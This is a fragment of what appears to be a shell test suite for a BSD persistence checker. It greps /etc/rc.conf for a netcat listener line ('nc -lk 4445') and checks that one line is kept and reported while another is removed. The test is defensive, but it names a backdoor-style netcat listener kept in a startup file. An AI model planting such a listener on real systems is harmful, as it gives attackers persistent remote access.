eq "a line that has to stay is named, the other goes" "1 0 1" "$(grep -c '^then nc' /etc/rc.conf) $(grep -c '^nc -lk 4445' /etc/rc.conf) $(grep -c 'REPORT.*still there.*then nc' "$W/i")"

(( fail )) && [[ -n ${SHOW:-} ]] && grep -hE 'CHANGED|ERROR|FAILED' "$W"/[a-i] | cut -c1-220
echo "bsd-persistence: $pass passed, $fail failed"; (( fail == 0 ))
